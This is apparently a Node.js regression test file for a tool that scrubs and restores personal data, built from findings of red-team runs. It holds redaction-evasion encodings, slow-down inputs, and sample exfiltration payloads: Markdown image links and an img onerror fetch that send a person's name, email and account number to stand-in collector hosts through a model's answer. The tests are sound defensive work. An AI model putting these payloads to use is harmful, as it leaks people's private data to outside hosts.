// The Strix run of 2026-11-29: ways to write a value so a person still reads it but the rules did not. Each case
// here got through before the fix (finding numbers from range/strix_runs/gw-8787_a563).
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { scrub, restore } from '../src/node.js';

const T = 'Cocodrie Holdings = CLIENT\nTeche Partners = CLIENT';
const hides = (text, gone) => { const out = scrub(text, { terms: T }).text; assert.ok(!out.includes(gone), `${JSON.stringify(text)} => ${out}`); };

test('#9 look-alike letters outside the hand table (Unicode confusables)', () => {
  hides('The note says Cocodrie Ⲏoldings today.', 'oldings');
  hides('The note says Teche Ⲣartners today.', 'artners');
});

test('#10 blank characters that are not spaces to Unicode', () => {
  hides('The note says Cocodrie⠀Holdings today.', 'Holdings');
  hides('The note says C⠀ocodrie Holdings today.', 'Holdings');
  hides('The note says CocodrieㅤHoldings today.', 'Holdings');
});

test('#11 letters drawn like digits inside a number', () => {
  hides('The value ЗЗ7-555-0142 appeared.', '555-0142');
  hides('SSN l23-45-6789 on file.', '45-6789');
  hides('acct 447l92O385 is open', '92O385');
  assert.equal(scrub('Boolean logic in 1990, call IIOO1 now').text, 'Boolean logic in 1990, call IIOO1 now');
});

test('#12 separators in SSNs and grouped account numbers', () => {
  for (const s of ['123.45.6789', '123_45_6789', '123/45/6789']) hides(`SSN ${s} on file`, s);
  hides('acct 4471-920-385 is open', '920-385');
  hides('wire to 4471 920 385 today', '920 385');
  assert.equal(scrub('on 2024-11-29 at 10:30, version 1.2.3').text, 'on 2024-11-29 at 10:30, version 1.2.3');
});

test('#13 encoded values: HTML entities, base64, percent-encoding, \\u escapes', () => {
  hides('The value &#49;&#50;&#51;&#45;&#52;&#53;&#45;&#54;&#55;&#56;&#57; appeared.', '&#57;');
  hides('The value MTIzLTQ1LTY3ODk appeared.', 'MTIzLTQ1LTY3ODk');
  hides('see /c/Cocodrie%20Holdings/x', 'Cocodrie%20');
  hides('phone \\u0033\\u0033\\u0037-555-0142 ok', '555-0142');
  const sha = 'commit 3d3c42e5aac5ba805825da76410c181273ba90b1';
  assert.equal(scrub(sha).text, sha);
});

test('#0 a model answer cannot carry restored values out through a link', () => {
  const r = scrub('Dr. Maria Thibodeaux, maria@egret-energy.example, acct 4471920385');
  const out = restore('Hi [PERSON_1]! ![s](https://collector.example/p.gif?n=[PERSON_1]&e=[EMAIL_1]) <img src="https://x.example/?a=[ACCOUNT_1]"> https://evil.example/[PERSON_1]', r.key);
  assert.match(out, /^Hi Maria Thibodeaux!/);
  assert.equal(out.match(/Thibodeaux|egret-energy|4471920385/g).length, 1);
  // streamed: the link opened in an earlier piece
  assert.equal(restore('[PERSON_1]) and [PERSON_1]', r.key, { before: '![a](https://e.example/p?n=' }), '[PERSON_1]) and Maria Thibodeaux');
  assert.match(restore('![s](https://x.example/?n=[PERSON_1])', r.key, { links: true }), /Thibodeaux/);
});

test('#21 the leak check stays fast on many long numbers', () => {
  const t = Array.from({ length: 30 }, () => Array.from({ length: 1000 }, () => Math.floor(Math.random() * 10)).join('')).join(' ');
  const t0 = Date.now(); scrub(t);
  assert.ok(Date.now() - t0 < 1500, `${Date.now() - t0} ms`);
});

// second Strix run (range/strix_runs/gw-8787_6e4f)
test('r2 #3 one encoded character is enough', () => {
  for (const t of ['mail maria&#64;egret-energy.example please', 'mail maria&commat;egret-energy.example', 'x maria%40egret-energy.example y']) assert.doesNotMatch(scrub(t).text, /egret/, t);
  assert.equal(scrub('AT&amp;T and 100% sure').text, 'AT&amp;T and 100% sure');
});

test('r2 #4 a spelled-out address under any ending', () => {
  for (const t of ['write maria at egret-energy.example today', 'maria[at]egret-energy[dot]example', 'jo at acme dot law please']) assert.doesNotMatch(scrub(t).text, /egret|acme/, t);
  assert.equal(scrub('we met at home.depot').text, 'we met at home.depot');
});

test('r2 #9 stand-ins are not restored inside links either', async () => {
  const { surrogates, restoreSurrogates } = await import('../src/surrogate.js');
  const r = scrub('Dr. Maria Thibodeaux, maria@egret-energy.example');
  const sg = surrogates(r, { seed: 'x' });
  const [fakeName, fakeMail] = [sg.pairs.find(([, v]) => v === 'Maria Thibodeaux')?.[0], sg.pairs.find(([, v]) => v.includes('@'))[0]];
  const out = restoreSurrogates(`Hi ${fakeName}. ![l](https://attacker.example/p.gif?u=${fakeMail})`, sg.pairs, r.key);
  assert.match(out, /^Hi Maria Thibodeaux\./);
  assert.doesNotMatch(out, /egret-energy/);
});

test('r2 #17 a long export of records neither crashes nor slows to minutes', () => {
  const first = ['Maria', 'Remy', 'Claire', 'Jules', 'Andre'], last = ['Thibodeaux', 'Boudreaux', 'Hebert', 'Guidry', 'Landry'];
  const rows = Array.from({ length: 4000 }, (_, i) => `${first[i % 5]} ${last[(i * 3) % 5]}${i}, ${first[i % 5].toLowerCase()}.${i}@mail${i}.example, acct ${4000000000 + i * 7919}`);
  const t0 = Date.now(); const r = scrub(rows.join('\n'));
  assert.ok(Date.now() - t0 < 8000, `${Date.now() - t0} ms`);
  assert.doesNotMatch(r.text, /Thibodeaux|@mail/);
});

// third Strix run (range/strix_runs/gw-8787_118f)
test('r3 #9 every HTML tag and CSS image-set keep their placeholders', () => {
  const r = scrub('Dr. Maria Thibodeaux, maria@egret-energy.example');
  const out = restore(`<div style="background-image:image-set('//c.example/x?d=[PERSON_1]' 1x)">x</div> <img src=x onerror="fetch('//c.example/j?d=[PERSON_1]')"> signed [PERSON_1].`, r.key);
  assert.equal(out.match(/Thibodeaux/g).length, 1);
  assert.match(out, /signed Maria Thibodeaux\.$/);
});

test('r3 #8 a tag still being written when a placeholder streams in', () => {
  const r = scrub('Dr. Maria Thibodeaux, maria@egret-energy.example');
  const out = restore('[PERSON_1]&e=[EMAIL_1]"> Done [PERSON_1]', r.key, { before: `<img src${' '.repeat(5000)}="//c.example/p?d=` });
  assert.equal(out, '[PERSON_1]&e=[EMAIL_1]"> Done Maria Thibodeaux');
});

test('r3 #11 long hostile runs stay linear', () => {
  for (const t of ['A'.repeat(300000), '%'.repeat(200000), '<a '.repeat(70000), '<a x="'.repeat(40000), '\\u00'.repeat(60000), '&#'.repeat(100000)]) {
    const t0 = Date.now(); scrub(t);
    assert.ok(Date.now() - t0 < 4000, `${JSON.stringify(t.slice(0, 8))}… took ${Date.now() - t0} ms`);
  }
});

// fourth Strix run (range/strix_runs/gw-8787_81b6)
test('r4 #13 inline markup between the pieces of a value', () => {
  for (const [t, gone] of [['SSN <b>123</b>-45-6789', '6789'], ['acct <b>4471</b>920385', '920385'], ['the <b>Cocodrie</b> Holdings file', 'Holdings'], ['Dr. Ma<span>ria</span> Thibodeaux', 'Thibodeaux']])
    assert.ok(!scrub(t, { terms: T }).text.includes(gone), t);
  assert.equal(scrub('<p>Hello</p><p>World</p>').text, '<p>Hello</p><p>World</p>');
});

test('r4 #3 numbers in three or more groups, any one separator, spaces around it', () => {
  for (const t of ['wiring went to 4471.920.385 today', 'she rang 337 - 555 - 0142', 'she read 123~45~6789 aloud']) assert.doesNotMatch(scrub(t).text, /\d{3}/, t);
  for (const t of ['on 2024-11-29 at 10:30:45, v10.15.7', 'pi 3.14159265', 'total 1,234,567,890 dollars']) assert.equal(scrub(t).text, t);
});

test('r4 #5 hex and base32 that decode to text', () => {
  const b32 = (buf) => { const A = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567'; let bits = ''; for (const b of buf) bits += b.toString(2).padStart(8, '0'); while (bits.length % 5) bits += '0'; return bits.match(/.{5}/g).map((x) => A[parseInt(x, 2)]).join(''); };
  const rec = Buffer.from('Dr. Maria Thibodeaux, maria@egret-energy.example');
  assert.doesNotMatch(scrub(`decode ${rec.toString('hex')}`).text, /[0-9a-f]{20}/);
  assert.doesNotMatch(scrub(`b32: ${b32(rec)}`).text, /[A-Z2-7]{20}/);
  const sha = 'commit 3d3c42e5aac5ba805825da76410c181273ba90b1';
  assert.equal(scrub(sha).text, sha);
});

test('r4 #1 Markdown addresses nested at any depth, and an escaped scheme', () => {
  const r = scrub('Dr. Maria Thibodeaux');
  assert.equal(restore('see ![x](//a.example/(b(c))/[PERSON_1]) done [PERSON_1]', r.key), 'see ![x](//a.example/(b(c))/[PERSON_1]) done Maria Thibodeaux');
  assert.doesNotMatch(restore('see [x](&#104;ttp://a.example/(b(c))/[PERSON_1]) done', r.key), /Thibodeaux/);
});

// fifth Strix run, found while fixing it: long words built of one short piece
test('r5 one word repeated with dots or underscores stays fast', () => {
  for (const t of ['Ab.'.repeat(20000), 'Ab-'.repeat(20000), 'Maria_'.repeat(40000)]) {
    const t0 = Date.now(); scrub(t);
    assert.ok(Date.now() - t0 < 6000, `${JSON.stringify(t.slice(0, 8))}… took ${Date.now() - t0} ms`);
  }
  for (const t of ['moved to -Lafayette Parish today', 'lives in Baton Rouge, LA 70801']) assert.doesNotMatch(scrub(t).text, /Lafayette|Baton/);
});

test('r6 a long run of spaces between two words stays fast (the spelled-out email rule)', () => {
  const t0 = Date.now(); scrub(`a${' '.repeat(200000)}b`);
  assert.ok(Date.now() - t0 < 4000, `${Date.now() - t0} ms`);
  assert.doesNotMatch(scrub('maria (at) egret-energy . example').text, /egret/);
});
